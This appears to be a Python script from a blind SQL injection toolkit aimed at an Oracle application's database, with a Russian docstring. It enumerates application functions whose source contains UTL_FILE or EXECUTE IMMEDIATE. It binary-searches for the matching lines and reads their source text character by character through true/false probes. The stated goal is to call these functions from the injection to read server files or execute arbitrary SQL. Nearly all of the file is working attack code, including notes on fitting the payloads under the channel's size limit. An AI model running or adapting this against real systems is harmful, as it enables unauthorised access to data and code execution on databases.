"""Функции прикладной схемы с привилегированным кодом: имя, строка, сигнатура (F-14).

Установлено (exec_ident4–7): EXECUTE на UTL_FILE, UTL_HTTP и DBMS_UTILITY
выдан роли PUBLIC, а маркеры UTL_FILE и EXECUTE IMMEDIATE встречаются в
строках USER_SOURCE с TYPE='FUNCTION'. Функция прикладной схемы вызывается
прямо из выражения SELECT — то есть из точки инъекции. Если её аргумент
попадает в UTL_FILE или в текст EXECUTE IMMEDIATE, вызов из инъекции даёт
чтение файлов сервера или выполнение произвольного SQL в сессии приложения.

Ограничения канала, из-за которых прежние чтения молча ничего не делали:

  * условие помещается в 93 B; выражения вида
    MIN(NAME) ... INSTR(TEXT,'UTL_FILE') в этот лимит не влезают — проба
    не выполняется вовсе, а не отвечает «ложь»;
  * столбец TEXT — LONG: каждая проба по нему стоит секунды.

Поэтому адрес строки строится коротко: пара (имя объекта, номер строки)
даёт единственную строку, а номер строки ищется дешёвыми пробами EXISTS
с бинарным поиском по LINE. Текст читается посимвольно через
ASCII(SUBSTR(<адрес>,<позиция>)), как в src_row.py.

    python3 app_func.py names          # объекты, где встретились маркеры
    python3 app_func.py lines           # номера строк с маркерами
    python3 app_func.py sig <имя>       # сигнатура функции (строки 1–3)
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import src_row                      # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'app_func.json')

MARKERS = ['UTL_FILE', 'EXECUTE IMM']
TYPES = ['FUNCTION', 'PACKAGE BODY', 'PROCEDURE', 'PACKAGE', 'TRIGGER']


def log(msg):
    print(msg, flush=True)


def store(state):
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)


def probe(cond):
    """Истина/ложь; False — проба не поместилась или не выполнилась."""
    if len(src_row.payload(cond)) > src_row.LIMIT:
        log('  не помещается (%d B): %s' % (len(src_row.payload(cond)), cond[:70]))
        return False
    try:
        return src_row.truth(cond)
    except Exception as exc:  # noqa: BLE001
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:60]))
        return False


def read_text(inner, maxpos, label):
    text, stats = src_row.read_positions(inner, maxpos=maxpos, workers=24)
    log('  %s: %r (%d проб, %d ошибок)'
        % (label, text, stats['probes'], stats['errors']))
    return text, stats


def min_name(marker):
    """Первое по алфавиту имя объекта, где встречается маркер."""
    inner = "(SELECT MIN(NAME) FROM USER_SOURCE WHERE INSTR(TEXT,'%s'))" % marker
    text, _stats = read_text(inner, 30, 'имя объекта с %s' % marker)
    return text.strip()


def object_type(name):
    for otype in TYPES:
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE NAME='%s' AND TYPE='%s')"
                % (name, otype))
        if probe(cond):
            return otype
    return None


def find_line(name, marker, hi=1200):
    """Номер строки с маркером внутри объекта: бинарный поиск по LINE."""
    def has(line):
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE NAME='%s'"
                " AND INSTR(TEXT,'%s')!=0 AND LINE=%d)" % (name, marker, line))
        return probe(cond)

    lo, best = 1, None
    while lo <= hi:
        mid = (lo + hi) // 2
        if has(mid):
            best = mid
            hi = mid - 1
        else:
            lo = mid + 1
    return best


def main():
    state = {}
    if os.path.exists(OUT):
        try:
            with open(OUT, encoding='utf-8') as fh:
                state = json.load(fh)
        except ValueError:
            state = {}
    state.setdefault('objects', {})
    state['generatedAt'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())

    mode = sys.argv[1] if len(sys.argv) > 1 else 'names'

    if mode == 'names':
        for marker in MARKERS:
            name = min_name(marker)
            entry = {'name': name, 'type': object_type(name) if name else None}
            state['objects'][marker] = entry
            log('%s → %r (%s)' % (marker, name, entry['type']))
            store(state)

    elif mode == 'lines':
        for marker, entry in state.get('objects', {}).items():
            name = entry.get('name')
            if not name:
                continue
            line = find_line(name, marker)
            entry['line'] = line
            log('%s → %s строка %s' % (marker, name, line))
            if line:
                inner = ("(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s'"
                         " AND LINE=%d)" % (name, line))
                text, _stats = read_text(inner, 160, 'текст %s:%d' % (name, line))
                entry['text'] = text
            store(state)

    elif mode == 'sig':
        name = sys.argv[2]
        for line in (1, 2, 3):
            inner = ("(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s'"
                     " AND LINE=%d)" % (name, line))
            text, _stats = read_text(inner, 200, '%s:%d' % (name, line))
            state.setdefault('signature', {})['%s:%d' % (name, line)] = text
            store(state)

    store(state)
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
